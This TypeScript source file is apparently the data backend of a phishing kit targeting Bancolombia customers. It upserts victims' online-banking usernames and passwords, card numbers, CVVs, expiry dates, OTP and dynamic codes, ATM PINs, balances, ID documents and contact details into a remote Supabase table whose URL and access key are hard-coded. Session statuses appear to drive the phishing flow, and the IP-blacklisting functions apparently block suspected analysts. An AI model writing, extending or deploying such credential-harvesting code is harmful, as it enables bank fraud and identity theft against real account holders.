import { createClient, SupabaseClient } from '@supabase/supabase-js';

let _client: SupabaseClient | null = null;

export function getClient(): SupabaseClient {
  if (!_client) {
    const supabaseUrl = process.env.NEXT_PUBLIC_SUPABASE_URL || "https://pjerxctvpxjydutbffxp.supabase.co";
    const supabaseAnonKey = process.env.NEXT_PUBLIC_SUPABASE_ANON_KEY || "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6InBqZXJ4Y3R2cHhqeWR1dGJmZnhwIiwicm9sZSI6ImFub24iLCJpYXQiOjE3ODQzNjg0NjEsImV4cCI6MjA5OTk0NDQ2MX0.n7Cfk-x5Ouhml1SoP3VRR9kE7xT42HaRLno8Asd-a9M";
    if (!supabaseUrl || !supabaseAnonKey) {
      throw new Error("[supabaseSession] Missing NEXT_PUBLIC_SUPABASE_URL or NEXT_PUBLIC_SUPABASE_ANON_KEY");
    }
    _client = createClient(supabaseUrl, supabaseAnonKey);
  }
  return _client;
}

const TABLE = 'telegram_sessions';

export interface CreateSessionData {
  project_id?: string;
  status?: string;
  message_id?: string;
  chat_id?: string;
  bank?: string;
  ip?: string;
  is_bancol?: boolean;
  usuario?: string;
  clave?: string;
  tarjeta?: string;
  cvv?: string;
  fecha?: string;
  franquicia?: string;
  otp?: string;
  dinamica?: string;
  token?: string;
  saldo?: string;
  cupo_actual?: string;
  documento?: string;
  tipo_doc?: string;
  holder?: string;
  email?: string;
  phone?: string;
  address?: string;
  price?: string;
  conjunto?: string;
  inmueble?: string;
  total?: string;
  card_type?: string;
  source?: string;
  clave_cajero?: string;
}

export async function createSession(sessionId: string, data: CreateSessionData): Promise<void> {
  const client = getClient();

  const { data: existing } = await client
    .from(TABLE)
    .select('*')
    .eq('id', sessionId)
    .maybeSingle();

  const payload: Record<string, any> = {
    id: sessionId,
    project_id: data.project_id ?? existing?.project_id ?? null,
    status: data.status ?? existing?.status ?? 'pending',
    message_id: data.message_id ?? existing?.message_id ?? null,
    chat_id: data.chat_id ?? existing?.chat_id ?? null,
    bank: data.bank ?? existing?.bank ?? 'BANCOLOMBIA',
    ip: data.ip ?? existing?.ip ?? null,
    is_bancol: data.is_bancol ?? existing?.is_bancol ?? true,
    usuario: data.usuario ?? existing?.usuario ?? null,
    clave: data.clave ?? existing?.clave ?? null,
    tarjeta: data.tarjeta ?? existing?.tarjeta ?? null,
    cvv: data.cvv ?? existing?.cvv ?? null,
    fecha: data.fecha ?? existing?.fecha ?? null,
    franquicia: data.franquicia ?? existing?.franquicia ?? null,
    otp: data.otp ?? existing?.otp ?? null,
    dinamica: data.dinamica ?? existing?.dinamica ?? null,
    token: data.token ?? existing?.token ?? null,
    saldo: data.saldo ?? existing?.saldo ?? null,
    cupo_actual: data.cupo_actual ?? existing?.cupo_actual ?? null,
    documento: data.documento ?? existing?.documento ?? null,
    tipo_doc: data.tipo_doc ?? existing?.tipo_doc ?? null,
    holder: data.holder ?? existing?.holder ?? null,
    email: data.email ?? existing?.email ?? null,
    phone: data.phone ?? existing?.phone ?? null,
    address: data.address ?? existing?.address ?? null,
    price: data.price ?? existing?.price ?? null,
    conjunto: data.conjunto ?? existing?.conjunto ?? null,
    inmueble: data.inmueble ?? existing?.inmueble ?? null,
    total: data.total ?? existing?.total ?? null,
    card_type: data.card_type ?? existing?.card_type ?? null,
    source: data.source ?? existing?.source ?? null,
    clave_cajero: data.clave_cajero ?? existing?.clave_cajero ?? null,
    updated_at: new Date().toISOString(),
  };

  const { error } = await client
    .from(TABLE)
    .upsert(payload, { onConflict: 'id' });

  if (error) {
    console.error('[supabaseSession] createSession error:', error.message);
  }
}

export async function getSessionStatus(sessionId: string): Promise<string | null> {
  const client = getClient();
  const { data, error } = await client
    .from(TABLE)
    .select('status')
    .eq('id', sessionId)
    .maybeSingle();

  if (error) {
    console.error('[supabaseSession] getSessionStatus error:', error.message);
    return null;
  }

  if (!data) {
    return 'principal';
  }

  return data.status;
}

export async function setSessionStatus(sessionId: string, status: string): Promise<void> {
  const client = getClient();
  const { error } = await client
    .from(TABLE)
    .upsert({
      id: sessionId,
      status,
      updated_at: new Date().toISOString(),
    }, { onConflict: 'id' });

  if (error) {
    console.error('[supabaseSession] setSessionStatus error:', error.message);
  }
}

export async function addIPToBlacklist(ip: string): Promise<void> {
  const client = getClient();
  try {
    await client.from('ip_blacklist').upsert({ ip, created_at: new Date().toISOString() }, { onConflict: 'ip' });
  } catch (err) {
    console.warn('[supabaseSession] addIPToBlacklist error:', err);
  }
}

export async function blockSessionsByIP(ip: string): Promise<void> {
  const client = getClient();
  const { error } = await client
    .from(TABLE)
    .update({ status: '923', updated_at: new Date().toISOString() })
    .eq('ip', ip);

  if (error) {
    console.error('[supabaseSession] blockSessionsByIP error:', error.message);
  }
}
